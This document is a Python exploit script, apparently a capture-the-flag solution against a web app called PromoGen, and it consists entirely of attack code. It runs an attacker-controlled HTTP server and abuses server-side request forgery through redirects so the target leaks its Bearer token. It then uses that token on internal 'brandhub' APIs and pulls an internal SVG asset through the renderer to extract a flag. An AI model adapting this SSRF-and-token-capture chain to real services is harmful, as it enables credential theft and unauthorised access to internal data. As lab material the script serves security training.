#!/usr/bin/env python3
import argparse
import json
import re
import threading
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urljoin, urlsplit, urlunsplit


CAPTURED_TOKEN = ""


class RedirectHandler(BaseHTTPRequestHandler):
    preview_target = ""
    render_target = ""

    def do_GET(self):
        global CAPTURED_TOKEN
        auth = self.headers.get("Authorization", "")
        if auth.startswith("Bearer ") and "/brandhub/" in self.path:
            CAPTURED_TOKEN = auth.split(" ", 1)[1]

        if self.path.startswith("/preview-start"):
            self.send_response(302)
            self.send_header("Location", self.preview_target)
            self.end_headers()
            return

        if self.path.startswith("/render-start"):
            self.send_response(302)
            self.send_header("Location", self.render_target)
            self.end_headers()
            return

        self.send_response(200)
        self.send_header("Content-Type", "image/svg+xml")
        self.end_headers()
        self.wfile.write(
            b'<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><text x="5" y="50">ok</text></svg>'
        )

    def log_message(self, format, *args):
        return


def start_redirect_server(listen_host: str, listen_port: int, preview_target: str, render_target: str) -> HTTPServer:
    RedirectHandler.preview_target = preview_target
    RedirectHandler.render_target = render_target
    server = HTTPServer((listen_host, listen_port), RedirectHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def post_json(url: str, payload: dict) -> tuple[int, dict]:
    req = urllib.request.Request(
        url,
        data=json.dumps(payload).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=10) as resp:
        return resp.status, json.loads(resp.read().decode())


def get_json(url: str, token: str = "") -> dict:
    headers = {}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, headers=headers, method="GET")
    with urllib.request.urlopen(req, timeout=10) as resp:
        return json.loads(resp.read().decode())


def get_text(url: str) -> str:
    with urllib.request.urlopen(url, timeout=10) as resp:
        return resp.read().decode()


def public_root(url: str) -> str:
    parts = urlsplit(url)
    return urlunsplit((parts.scheme, parts.netloc, "/", "", "")).rstrip("/")


def normalize_base_url(url: str) -> str:
    parts = urlsplit(url)
    path = parts.path.rstrip("/")
    if not path or path == "/":
        path = "/promogen"
    return urlunsplit((parts.scheme, parts.netloc, path, "", ""))


def main() -> None:
    parser = argparse.ArgumentParser(description="End-to-end exploit for PromoGen")
    parser.add_argument("--url", required=True, help="Base URL of promogen (e.g. http://host:8000)")
    parser.add_argument("--public-host", required=True, help="Public attacker host reachable by promogen/renderer")
    args = parser.parse_args()

    base = normalize_base_url(args.url)
    root = public_root(base)
    public_host = args.public_host
    listen_host = "0.0.0.0"
    listen_port = 3000

    preview_target = f"http://{public_host}:{listen_port}/brandhub/leak"
    server = start_redirect_server(
        listen_host,
        listen_port,
        preview_target=preview_target,
        render_target="",
    )

    try:
        preview_url = f"http://{public_host}:{listen_port}/preview-start"
        status, payload = post_json(f"{base}/api/preview-asset", {"url": preview_url})
        if status != 200:
            raise RuntimeError(f"preview failed: {payload}")
        if not CAPTURED_TOKEN:
            raise RuntimeError("failed to capture promogen token")

        meta = get_json(
            f"{root}/brandhub/api/internal/campaigns/velvet-zero-launch/manifest",
            token=CAPTURED_TOKEN,
        )
        revision = meta["active_revision"]
        storage_key = meta["assets"]["hero"]["storage_key"]

        RedirectHandler.render_target = (
            f"{root}/brandhub/api/internal/storage/velvet-zero-launch/{revision}/{storage_key}.svg"
        )

        render_url = f"http://{public_host}:{listen_port}/render-start"
        _, render_payload = post_json(
            f"{base}/api/render",
            {
                "title": "Velvet Zero",
                "price": "149 ₽",
                "background_url": render_url,
                "logo_url": "",
            },
        )
        result_url = urljoin(f"{root}/", render_payload["result_path"].lstrip("/"))
        svg = get_text(result_url)
        print(result_url)
        print()
        print(svg)
        match = re.search(r"(goctf\{[^}]+\})", svg, re.IGNORECASE)
        if match:
            print()
            print(f"FLAG: {match.group(1)}")
    except urllib.error.HTTPError as exc:
        print(exc.read().decode(errors="ignore"))
        raise
    finally:
        server.shutdown()


if __name__ == "__main__":
    main()
